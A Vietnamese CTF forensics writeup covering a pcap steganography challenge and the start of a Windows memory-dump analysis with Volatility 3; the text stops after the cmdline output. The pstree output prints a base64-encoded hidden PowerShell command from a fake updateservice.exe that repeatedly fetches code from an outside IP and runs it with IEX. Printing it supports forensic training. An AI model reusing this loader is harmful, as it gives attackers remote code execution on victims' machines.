---
title: "KCSC Recruitment 2027 — Forensics Writeups"
date: 2026-12-24T20:00:00+07:00
categories: ["CTF Writeups"]
tags: ["CTF", "Digital Forensics"]
cover: "images/posts_cover/kcsc-recruitment-2027.webp"
banner: "images/posts_cover/kcsc-recruitment-2027.webp"
description: "Cảm ơn b do2z57 đã share chall để làm 1.Her last message 496 Easy Steg do2z57 0 0 'khong phai do em ma la do anh i' - 20:07 19-11-2023 2 parts Link:..."
---

Cảm ơn b do2z57 đã share chall để làm

# 1.Her last message
496
Easy Steg

do2z57
0 0

"khong phai do em ma la do anh i" - 20:07 19-11-2023

    2 parts

Link: https://actvneduvn-my.sharepoint.com/:u:/g/personal/at210242_actvn_edu_vn/IQBkuNo3vjTMRoEVBI5RSXRuAYveG7yJAzFlkj5KbYEuHHo?e=jKAepm

Format: KCSC{...}
View Hint: Hint #1

LOCAL
View Hint: Hint #2

khắc xuất khắc xuất

sort

Khắc nhập khắc nhập

chall cho 1 file ``challenge.pcap`` 

![image](images/001-S1VFIUYWQg.webp)

kiểm tra qua thì phần lớn lưu lượng trong file là traffic nhiễu (QUIC, HTTPS, DNS truy vấn ra Internet). Dựa vào Hint #1 (LOCAL), tiến hành lọc các gói tin giao tiếp trong mạng nội bộ (192.168.187.0/24) và loại bỏ traffic DNS (port 53):

![image](images/002-B1lpLLKZ7g.webp)
Có thể thấy toàn bộ phần nhiễu biến mất, chỉ còn lại một luồng UDP duy nhất rất đáng nghi giữa 192.168.187.171 (port 35111) và 192.168.187.177 (port 8081) với tổng cộng 5,028 gói tin.

Thử follow 1 gói bất kỳ thì thấy gói nào cũng có chữ ``acec`` nằm ngay ở đầu phần dữ liệu, còn ngay trước chữ acec là 2 byte giá trị thay đổi liên tục qua từng gói. Theo sau là acec rồi tới chuỗi ``KMYE4VCRGNZXOYTLMRTGCRCCNBKG2ZDGKJ5EKMCN.png`` -> phần dữ liệu bên trong có vẻ như là dữ liệu nhị phân của một file ảnh PNG bị cắt nhỏ ra. Sau khi Sau khi chạy script ghép các mảnh từ 1 đến 5027 lại, thì đã khôi phục được ảnh 

![image](images/003-BkWOFUK-7e.webp)

Tên file cũng khá lạ nên check trước trên cyberchef thì biết được đoạn mã này là mã base32 sau đó thu dược 1 chuỗi base64 và kết quả cuối được part 1: ``KCSC{0nG_h0aNg_G14``

![image](images/004-B16CKUKWQg.webp)

kiểm tra dung lượng của ảnh thì thấy cũng khá lớn nên chắc part 2 sẽ nằm trong ảnh

![image](images/005-H1imqUtW7l.webp)

Điển hình của check ảnh chắc là LSB rùi ; sau khi ném cho tool check thì được 1 đoạn mã 

![image](images/006-rksccLFWQx.webp)

``KY4TQVTOPBBFQM2CPFGUIZDWLF5EETLGKE6T2===bN``
Tiếp tục decode tiếp bằng cyberchef thôi và được nửa cuối của đoạn mã b64 giải được lúc nãy ``V98VnxBX3ByMDdvYzBMfQ==``

![image](images/007-SkWIiLKWQx.webp)

Flag: ``KCSC{0nG_h0aNg_G141_|V|A_pr07oc0L}
``
# 2.Whisper_en_Memory
KanroRikaKemem, t0b1
Vào một ngày đẹp trời, hệ thống giám sát nội bộ của KCSC ghi nhận một kết nối bất thường từ máy trạm của một thành viên đến một địa chỉ IP không xác định, kéo dài vài phút rồi ngắt đột ngột. Khi đội ứng cứu kiểm tra, không có file lạ nào trên máy, không có alert từ AV, không có log mạng chi tiết. Thành viên đó chỉ nhớ đã mở một file nào đó - file mở ra không có gì, tưởng bị lỗi nên bỏ qua. Điều duy nhất thu được là một memory dump, Không có gì khác. Nhiệm vụ của bạn là phân tích dump và dựng lại toàn bộ những gì đã xảy ra trong bộ nhớ của máy nạn nhân sáng hôm đó.

Format flag: KCSC{...} Flag được chia làm hai phần:

    Piece 1: Ẩn trong memory dump.
    Piece 2: Nhận sau khi trả lời đúng 10 câu hỏi trong quiz.txt và quiz.exe.

Link challenge: https://drive.google.com/file/d/1GRHt578pWa51ZkspbUEtGirZTbfm4ib3/view?usp=drive_link

Mật khẩu file .zip: t0b1

Sau khi giải nén xong thì được folder với nội dung sau

![image](images/008-BJZb1PtWQg.webp)

có 1 file quiz.exe nên chạy thử thì thấy có 10 câu hỏi 

![image](images/009-rydUHvFbml.webp)
vậy nên giải từng câu thôi
- Câu 1 :  Tên file thực thi độc hại đang chạy là gì?
     (chỉ tên file, vd: svchost.exe)
     
Bước đầu tiên khi đụng memory dump luôn là kiểm tra thông tin hệ điều hành và cây tiến trình. Dùng Volatility 3 chạy windows.info, windows.pstree và windows.cmdline lên memdump.raw 

```
python vol.py -f memdump.raw windows.info
python vol.py -f memdump.raw windows.pstree
python vol.py -f memdump.raw windows.cmdline
```
```
PS D:\kscs challenge\Whisper_en_Memory> python $vol -f memdump.raw windows.info
Volatility 3 Framework 2.28.0
Progress:  100.00               PDB scanning finished
Variable        Value

Kernel Base     0xf80306e09000
DTB     0x1ab000
Symbols file:///C:/Users/Le%20Duc%20Anh/volatility3/volatility3/symbols/windows/ntkrnlmp.pdb/DD08DD42692B43F199A079D60E79D217-1.json.xz
Is64Bit True
IsPAE   False
layer_name      0 WindowsIntel32e
memory_layer    1 FileLayer
KdVersionBlock  0xf803070fbcf8
Major/Minor     15.14393
MachineType     34404
KeNumberProcessors      2
SystemTime      2026-11-17 01:30:24+00:00
NtSystemRoot    C:\Windows
NtProductType   NtProductWinNt
NtMajorVersion  10
NtMinorVersion  0
PE MajorOperatingSystemVersion  10
PE MinorOperatingSystemVersion  0
PE Machine      34404
PE TimeDateStamp        Sat Jul 16 02:16:17 2016
PS D:\kscs challenge\Whisper_en_Memory> python $vol -f memdump.raw windows.pstree
Volatility 3 Framework 2.28.0
Progress:  100.00               PDB scanning finished
PID     PPID    ImageFileName   Offset(V)       Threads Handles SessionId       Wow64   CreateTime      ExitTime       Audit    Cmd     Path

4       0       System  0xb0890aa65040  107     -       N/A     False   2026-11-15 17:04:08.000000 UTC  N/A     -      --
* 260   4       smss.exe        0xb0890b9c3340  2       -       N/A     False   2026-11-15 17:04:08.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\smss.exe        -       -
** 420  260     smss.exe        0xb0890c330080  0       -       1       False   2026-11-15 17:04:10.000000 UTC  2026-11-15 17:04:10.000000 UTC  \Device\HarddiskVolume3\Windows\System32\smss.exe       -       -
*** 504 420     winlogon.exe    0xb0890c388080  5       -       1       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\winlogon.exe    winlogon.exe    C:\Windows\system32\winlogon.exe
**** 3712       504     userinit.exe    0xb0890cd83800  0       -       1       False   2026-11-15 17:04:48.000000 UTC 2026-11-15 17:05:11.000000 UTC   \Device\HarddiskVolume3\Windows\System32\userinit.exe   -       -
***** 3740      3712    explorer.exe    0xb0890cdbe800  59      -       1       False   2026-11-15 17:04:48.000000 UTC N/A      \Device\HarddiskVolume3\Windows\explorer.exe    C:\Windows\Explorer.EXE C:\Windows\Explorer.EXE
****** 3196     3740    CodeMeterCC.ex  0xb0890b19c800  1       -       1       False   2026-11-15 17:15:18.000000 UTC N/A      \Device\HarddiskVolume3\Program Files\CodeMeter\Runtime\bin\CodeMeterCC.exe     "C:\Program Files\CodeMeter\Runtime\bin\CodeMeterCC.exe" /q     C:\Program Files\CodeMeter\Runtime\bin\CodeMeterCC.exe
****** 3292     3740    vmtoolsd.exe    0xb0890d575800  6       -       1       False   2026-11-15 17:05:00.000000 UTC N/A      \Device\HarddiskVolume3\Program Files\VMware\VMware Tools\vmtoolsd.exe  "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe" -n vmusr    C:\Program Files\VMware\VMware Tools\vmtoolsd.exe
****** 4788     3740    MSASCuiL.exe    0xb0890d1ec080  3       -       1       False   2026-11-15 17:04:59.000000 UTC N/A      \Device\HarddiskVolume3\Program Files\Windows Defender\MSASCuiL.exe     "C:\Program Files\Windows Defender\MSASCuiL.exe"        C:\Program Files\Windows Defender\MSASCuiL.exe
**** 812        504     dwm.exe 0xb0890c4e4700  10      -       1       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\dwm.exe "dwm.exe"       C:\Windows\system32\dwm.exe
*** 436 420     csrss.exe       0xb0890c349080  10      -       1       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\csrss.exe       %SystemRoot%\system32\csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=sxssrv,4 ProfileControl=Off MaxRequestThreads=16    C:\Windows\system32\csrss.exe
* 2028  4       MemCompression  0xb0890c2c9040  16      -       N/A     False   2026-11-15 17:04:11.000000 UTC  N/A    --       -
360     328     csrss.exe       0xb0890becc080  9       -       0       False   2026-11-15 17:04:09.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\csrss.exe       %SystemRoot%\system32\csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=sxssrv,4 ProfileControl=Off MaxRequestThreads=16    C:\Windows\system32\csrss.exe
428     328     wininit.exe     0xb0890c333080  1       -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\wininit.exe     -       -
* 556   428     services.exe    0xb0890c3d4080  6       -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\services.exe    C:\Windows\system32\services.exe        C:\Windows\system32\services.exe
** 648  556     svchost.exe     0xb0890c4475c0  20      -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\system32\svchost.exe -k DcomLaunch   C:\Windows\system32\svchost.exe
*** 3396        648     ShellExperienc  0xb0890cf0c500  40      -       1       False   2026-11-15 17:04:49.000000 UTC N/A      \Device\HarddiskVolume3\Windows\SystemApps\ShellExperienceHost_cw5n1h2txyewy\ShellExperienceHost.exe    -      -
*** 1732        648     InstallAgentUs  0xb0890d13d800  6       -       1       False   2026-11-15 17:24:48.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\InstallAgentUserBroker.exe     C:\Windows\System32\InstallAgentUserBroker.exe -Embedding       C:\Windows\System32\InstallAgentUserBroker.exe
*** 5084        648     TiWorker.exe    0xb0890ccc8080  3       -       0       False   2026-11-17 01:24:06.000000 UTC N/A      \Device\HarddiskVolume3\Windows\WinSxS\amd64_microsoft-windows-servicingstack_31bf3856ad364e35_10.0.14393.0_none_36d3ccc3ddfd1ecb\TiWorker.exe  C:\Windows\winsxs\amd64_microsoft-windows-servicingstack_31bf3856ad364e35_10.0.14393.0_none_36d3ccc3ddfd1ecb\TiWorker.exe -Embedding    C:\Windows\winsxs\amd64_microsoft-windows-servicingstack_31bf3856ad364e35_10.0.14393.0_none_36d3ccc3ddfd1ecb\TiWorker.exe
*** 3628        648     RuntimeBroker.  0xb0890cd70800  17      -       1       False   2026-11-15 17:04:48.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\RuntimeBroker.exe      C:\Windows\System32\RuntimeBroker.exe -EmbeddingC:\Windows\System32\RuntimeBroker.exe
**** 4936       3628    cmd.exe 0xb0890ee27640  1       -       1       False   2026-11-17 01:28:37.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\cmd.exe "C:\Windows\system32\cmd.exe"   C:\Windows\system32\cmd.exe
***** 3780      4936    go-winpmem.exe  0xb0890ea0c080  8       -       1       False   2026-11-17 01:30:24.000000 UTC N/A      \Device\HarddiskVolume3\Windows\Temp\go-winpmem.exe     C:\Windows\Temp\go-winpmem.exe  acquire C:\Users\KanroRikaKemem\Desktop\memdump.raw     C:\Windows\Temp\go-winpmem.exe
***** 5708      4936    conhost.exe     0xb0890f3574c0  5       -       1       False   2026-11-17 01:28:37.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\conhost.exe    \??\C:\Windows\system32\conhost.exe 0x4 C:\Windows\system32\conhost.exe
*** 5388        648     dllhost.exe     0xb0890da66400  5       -       1       False   2026-11-15 17:06:02.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\dllhost.exe    C:\Windows\system32\DllHost.exe /Processid:{49F6E667-6658-4BD1-9DE9-6AF87F9FAF85}       C:\Windows\system32\DllHost.exe
*** 2480        648     WmiPrvSE.exe    0xb0890ca37800  12      -       0       False   2026-11-15 17:04:12.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\wbem\WmiPrvSE.exe      C:\Windows\system32\wbem\wmiprvse.exe   C:\Windows\system32\wbem\wmiprvse.exe
*** 824 648     SearchUI.exe    0xb0890bd65080  46      -       1       False   2026-11-16 09:37:35.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\SystemApps\Microsoft.Windows.Cortana_cw5n1h2txyewy\SearchUI.exe  -       -
*** 5524        648     dllhost.exe     0xb0890d177800  8       -       1       False   2026-11-17 01:30:25.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\dllhost.exe    -       -
*** 3928        648     InstallAgent.e  0xb0890cf99080  4       -       1       False   2026-11-15 17:24:48.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\InstallAgent.exe       C:\Windows\System32\InstallAgent.exe -EmbeddingC:\Windows\System32\InstallAgent.exe
*** 444 648     SkypeHost.exe   0xb0890baaa680  9       -       1       False   2026-11-16 09:37:23.000000 UTC  N/A    \Device\HarddiskVolume3\Program Files\WindowsApps\Microsoft.SkypeApp_11.4.86.0_x64__kzf8qxf38zg5c\SkypeHost.exe  -      -
*** 4956        648     WmiPrvSE.exe    0xb0890cbee080  5       -       0       False   2026-11-16 09:36:23.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\wbem\WmiPrvSE.exe      C:\Windows\system32\wbem\wmiprvse.exe   C:\Windows\system32\wbem\wmiprvse.exe
** 1424 556     spoolsv.exe     0xb0890c77e800  9       -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\spoolsv.exe     C:\Windows\System32\spoolsv.exe C:\Windows\System32\spoolsv.exe
** 916  556     svchost.exe     0xb0890c531800  18      -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestrictedC:\Windows\System32\svchost.exe
** 1912 556     vmtoolsd.exe    0xb0890c278800  14      -       0       False   2026-11-15 17:04:11.000000 UTC  N/A    \Device\HarddiskVolume3\Program Files\VMware\VMware Tools\vmtoolsd.exe   "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"     C:\Program Files\VMware\VMware Tools\vmtoolsd.exe
** 668  556     svchost.exe     0xb0890c5503c0  27      -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\system32\svchost.exe -k LocalService C:\Windows\system32\svchost.exe
** 1960 556     MsMpEng.exe     0xb0890c292800  28      -       0       False   2026-11-15 17:04:11.000000 UTC  N/A    \Device\HarddiskVolume3\Program Files\Windows Defender\MsMpEng.exe       "C:\Program Files\Windows Defender\MsMpEng.exe"C:\Program Files\Windows Defender\MsMpEng.exe
** 1328 556     svchost.exe     0xb0890aaed080  6       -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestrictedC:\Windows\system32\svchost.exe
** 3376 556     svchost.exe     0xb0890cd05800  9       -       1       False   2026-11-15 17:04:47.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\system32\svchost.exe -k UnistackSvcGroup     C:\Windows\system32\svchost.exe
** 952  556     svchost.exe     0xb0890c52b5c0  23      -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\system32\svchost.exe -k LocalServiceNoNetwork       C:\Windows\system32\svchost.exe
** 4024 556     SearchIndexer.  0xb0890ce91780  16      -       0       False   2026-11-15 17:04:48.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\SearchIndexer.exe       C:\Windows\system32\SearchIndexer.exe /Embedding       C:\Windows\system32\SearchIndexer.exe
** 700  556     svchost.exe     0xb0890c442080  11      -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\system32\svchost.exe -k RPCSS        C:\Windows\system32\svchost.exe
** 4416 556     svchost.exe     0xb0890d5fd080  13      -       0       False   2026-11-17 01:24:04.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\System32\svchost.exe -k wsappx       C:\Windows\System32\svchost.exe
** 2500 556     msdtc.exe       0xb0890c9f7800  9       -       0       False   2026-11-15 17:04:12.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\msdtc.exe       -       -
** 836  556     svchost.exe     0xb0890d12c080  3       -       0       False   2026-11-16 09:36:24.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\System32\svchost.exe -k smphost      C:\Windows\System32\svchost.exe
** 1864 556     svchost.exe     0xb0890c25c800  8       -       0       False   2026-11-15 17:04:11.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\system32\svchost.exe -k appmodel     C:\Windows\system32\svchost.exe
** 2376 556     dllhost.exe     0xb0890c8f9080  12      -       0       False   2026-11-15 17:04:12.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\dllhost.exe     C:\Windows\system32\dllhost.exe /Processid:{02D4B3F1-FD88-11D1-960D-00805FC79235}       C:\Windows\system32\dllhost.exe
** 76   556     svchost.exe     0xb0890c553800  13      -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestrictedC:\Windows\System32\svchost.exe
*** 5576        76      dasHost.exe     0xb0890d42f800  3       -       0       False   2026-11-15 17:04:54.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\dasHost.exe    dashost.exe {525d7da6-4977-4836-bf2b51fd97c68474}      C:\Windows\system32\dashost.exe
** 1228 556     svchost.exe     0xb0890c635800  9       -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestrictedC:\Windows\System32\svchost.exe
*** 3844        1228    audiodg.exe     0xb0890fb25740  6       -       0       False   2026-11-17 01:28:35.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\audiodg.exe    C:\Windows\system32\AUDIODG.EXE 0x370   C:\Windows\system32\AUDIODG.EXE
** 4048 556     TrustedInstall  0xb0890d5a7080  4       -       0       False   2026-11-17 01:24:06.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\servicing\TrustedInstaller.exe   C:\Windows\servicing\TrustedInstaller.exe       C:\Windows\servicing\TrustedInstaller.exe
** 1112 556     svchost.exe     0xb0890c604800  18      -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\System32\svchost.exe -k NetworkService       C:\Windows\System32\svchost.exe
** 2908 556     NisSrv.exe      0xb0890cb30800  9       -       0       False   2026-11-15 17:04:13.000000 UTC  N/A    \Device\HarddiskVolume3\Program Files\Windows Defender\NisSrv.exe        "C:\Program Files\Windows Defender\NisSrv.exe" C:\Program Files\Windows Defender\NisSrv.exe
** 1888 556     VGAuthService.  0xb0890c26e400  2       -       0       False   2026-11-15 17:04:11.000000 UTC  N/A    \Device\HarddiskVolume3\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe        -       -
** 5480 556     svchost.exe     0xb0890d3d6800  13      -       0       False   2026-11-15 17:04:54.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\system32\svchost.exe -k LocalServiceAndNoImpersonation       C:\Windows\system32\svchost.exe
** 1640 556     CmWebAdmin.exe  0xb0890c5ac080  8       -       0       False   2026-11-15 17:15:12.000000 UTC  N/A    \Device\HarddiskVolume3\Program Files\CodeMeter\Runtime\bin\CmWebAdmin.exe       -       -
** 6124 556     CodeMeter.exe   0xb0890ac61080  13      -       0       False   2026-11-15 17:15:14.000000 UTC  N/A    \Device\HarddiskVolume3\Program Files\CodeMeter\Runtime\bin\CodeMeter.exe        "C:\Program Files\CodeMeter\Runtime\bin\CodeMeter.exe"  C:\Program Files\CodeMeter\Runtime\bin\CodeMeter.exe
** 880  556     svchost.exe     0xb0890c50e800  60      -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\system32\svchost.exe -k netsvcs      C:\Windows\system32\svchost.exe
*** 3344        880     sihost.exe      0xb0890b606800  8       -       1       False   2026-11-15 17:04:47.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\sihost.exe     sihost.exe      C:\Windows\system32\sihost.exe
*** 3420        880     taskhostw.exe   0xb0890cd18800  14      -       1       False   2026-11-15 17:04:47.000000 UTC N/A      \Device\HarddiskVolume3\Windows\System32\taskhostw.exe  taskhostw.exe {222A245B-E637-4AE9-A93F-A59CA119A75E}   C:\Windows\system32\taskhostw.exe
** 1904 556     vm3dservice.ex  0xb0890c294800  3       -       0       False   2026-11-15 17:04:11.000000 UTC  N/A    \Device\HarddiskVolume3\Program Files\VMware\VMware Tools\vm3dservice.exe        -       -
*** 2000        1904    vm3dservice.ex  0xb0890c878800  4       -       1       False   2026-11-15 17:04:11.000000 UTC N/A      \Device\HarddiskVolume3\Program Files\VMware\VMware Tools\vm3dservice.exe       -       -
** 1784 556     svchost.exe     0xb0890c1cd540  12      -       0       False   2026-11-15 17:04:11.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\svchost.exe     C:\Windows\System32\svchost.exe -k utcsvc       C:\Windows\System32\svchost.exe
* 564   428     lsass.exe       0xb0890c3cb800  8       -       0       False   2026-11-15 17:04:10.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\lsass.exe       C:\Windows\system32\lsass.exe   C:\Windows\system32\lsass.exe
5092    1772    MpCmdRun.exe    0xb0890c1e5800  5       -       0       False   2026-11-15 17:04:50.000000 UTC  N/A    \Device\HarddiskVolume3\Program Files\Windows Defender\MpCmdRun.exe      "C:\Program Files\Windows Defender\\MpCmdRun.exe" SpyNetService -RestrictPrivileges -AccessKey 0496D7F6-24CE-D486-C809-E621305ACEEE -Reinvoke   C:\Program Files\Windows Defender\MpCmdRun.exe
5920    5544    OneDrive.exe    0xb0890c449800  0       -       1       True    2026-11-15 17:05:15.000000 UTC  2026-11-15 17:06:01.000000 UTC  \Device\HarddiskVolume3\Users\KanroRikaKemem\AppData\Local\Microsoft\OneDrive\OneDrive.exe     --
3528    4684    OneDrive.exe    0xb0890da43080  26      -       1       True    2026-11-15 17:06:02.000000 UTC  N/A    \Device\HarddiskVolume3\Users\KanroRikaKemem\AppData\Local\Microsoft\OneDrive\OneDrive.exe       -       -
5624    1240    FTK Imager.exe  0xb0890da17080  9       -       1       False   2026-11-15 17:16:10.000000 UTC  N/A    \Device\HarddiskVolume3\Program Files\AccessData\FTK Imager\FTK Imager.exe       "C:\Program Files\AccessData\FTK Imager\FTK Imager.exe" C:\Program Files\AccessData\FTK Imager\FTK Imager.exe
1472    2448    updateservice.  0xb0890d03f080  1       -       1       False   2026-11-17 01:26:07.000000 UTC  N/A    \Device\HarddiskVolume3\Users\KanroRikaKemem\AppData\Roaming\Microsoft\Windows\updateservice.exe "C:\Users\KanroRikaKemem\AppData\Roaming\Microsoft\Windows\updateservice.exe"   C:\Users\KanroRikaKemem\AppData\Roaming\Microsoft\Windows\updateservice.exe
* 2608  1472    powershell.exe  0xb0890bbb1800  10      -       1       False   2026-11-17 01:26:07.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\WindowsPowerShell\v1.0\powershell.exe   powershell -WindowStyle Hidden -NonInteractive -enc JABoAD0AJwBoAHQAdABwADoALwAvADIAMwAuADkALgAyADYALgAxADAAMAA6ADgAMAA4ADAAJwA7ACQAaQBkAD0AWwBTAHkAcwB0AGUAbQAuAEQAaQBhAGcAbgBvAHMAdABpAGMAcwAuAFAAcgBvAGMAZQBzAHMAXQA6ADoARwBlAHQAQwB1AHIAcgBlAG4AdABQAHIAbwBjAGUAcwBzACgAKQAuAEkAZAA7AHcAaABpAGwAZQAoACQAdAByAHUAZQApAHsAdAByAHkAewAkAHcAYwA9AE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ADsAJAB3AGMALgBIAGUAYQBkAGUAcgBzAC4AQQBkAGQAKAAnAFUAcwBlAHIALQBBAGcAZQBuAHQAJwAsACcATQBvAHoAaQBsAGwAYQAvADUALgAwACAAKABXAGkAbgBkAG8AdwBzACAATgBUACAAMQAwAC4AMAA7ACAAVwBpAG4ANgA0ADsAIAB4ADYANAApACAAQQBwAHAAbABlAFcAZQBiAEsAaQB0AC8ANQAzADcALgAzADYAIAAoAEsASABUAE0ATAAsACAAbABpAGsAZQAgAEcAZQBjAGsAbwApACAAQwBoAHIAbwBtAGUALwAxADAAOQAuADAALgAwAC4AMAAgAFMAYQBmAGEAcgBpAC8ANQAzADcALgAzADYAJwApADsAJAByAD0AJAB3AGMALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAkAGgAKwAnAC8AYQBwAGkALwB1AHAAZABhAHQAZQA/AHAAaQBkAD0AJwArACQAaQBkACkAOwBpAGYAKAAkAHIAKQB7AEkARQBYACAAJAByAH0AfQBjAGEAdABjAGgAewB9ADsAUwB0AGEAcgB0AC0AUwBsAGUAZQBwACAANgAwAH0A    C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
** 4232 2608    conhost.exe     0xb0890d140480  1       -       1       False   2026-11-17 01:26:07.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\conhost.exe     \??\C:\Windows\system32\conhost.exe 0x4 C:\Windows\system32\conhost.exe
* 5276  1472    notepad.exe     0xb0890cdea080  2       -       1       False   2026-11-17 01:26:08.000000 UTC  N/A    \Device\HarddiskVolume3\Windows\System32\notepad.exe     "C:\Windows\System32\notepad.exe"       C:\Windows\System32\notepad.exe
PS D:\kscs challenge\Whisper_en_Memory> python $vol -f memdump.raw windows.cmdline
Volatility 3 Framework 2.28.0
Progress:  100.00               PDB scanning finished
PID     Process Args

4       System  -
260     smss.exe        -
360     csrss.exe       %SystemRoot%\system32\csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=sxssrv,4 ProfileControl=Off MaxRequestThreads=16
420     smss.exe        -
428     wininit.exe     -
436     csrss.exe       %SystemRoot%\system32\csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=sxssrv,4 ProfileControl=Off MaxRequestThreads=16
504     winlogon.exe    winlogon.exe
556     services.exe    C:\Windows\system32\services.exe
564     lsass.exe       C:\Windows\system32\lsass.exe
648     svchost.exe     C:\Windows\system32\svchost.exe -k DcomLaunch
700     svchost.exe     C:\Windows\system32\svchost.exe -k RPCSS
812     dwm.exe "dwm.exe"
880     svchost.exe     C:\Windows\system32\svchost.exe -k netsvcs
916     svchost.exe     C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted
952     svchost.exe     C:\Windows\system32\svchost.exe -k LocalServiceNoNetwork
76      svchost.exe     C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted
668     svchost.exe     C:\Windows\system32\svchost.exe -k LocalService
1112    svchost.exe     C:\Windows\System32\svchost.exe -k NetworkService
1228    svchost.exe     C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted
1328    svchost.exe     C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted
1424    spoolsv.exe     C:\Windows\System32\spoolsv.exe
1784    svchost.exe     C:\Windows\System32\svchost.exe -k utcsvc
1864    svchost.exe     C:\Windows\system32\svchost.exe -k appmodel
1888    VGAuthService.  -
1904    vm3dservice.ex  -
1912    vmtoolsd.exe    "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"
1960    MsMpEng.exe     "C:\Program Files\Windows Defender\MsMpEng.exe"
2028    MemCompression  -
2000    vm3dservice.ex  -
2376    dllhost.exe     C:\Windows\system32\dllhost.exe /Processid:{02D4B3F1-FD88-11D1-960D-00805FC79235}
2480    WmiPrvSE.exe    C:\Windows\system32\wbem\wmiprvse.exe
2500    msdtc.exe       -
2908    NisSrv.exe      "C:\Program Files\Windows Defender\NisSrv.exe"
3344    sihost.exe      sihost.exe
3376    svchost.exe     C:\Windows\system32\svchost.exe -k UnistackSvcGroup
3420    taskhostw.exe   taskhostw.exe {222A245B-E637-4AE9-A93F-A59CA119A75E}
3628    RuntimeBroker.  C:\Windows\System32\RuntimeBroker.exe -Embedding
3712    userinit.exe    -
3740    explorer.exe    C:\Windows\Explorer.EXE
4024    SearchIndexer.  C:\Windows\system32\SearchIndexer.exe /Embedding
3396    ShellExperienc  -
5092    MpCmdRun.exe    "C:\Program Files\Windows Defender\\MpCmdRun.exe" SpyNetService -RestrictPrivileges -AccessKey 0496D7F6-24CE-D486-C809-E621305ACEEE -Reinvoke
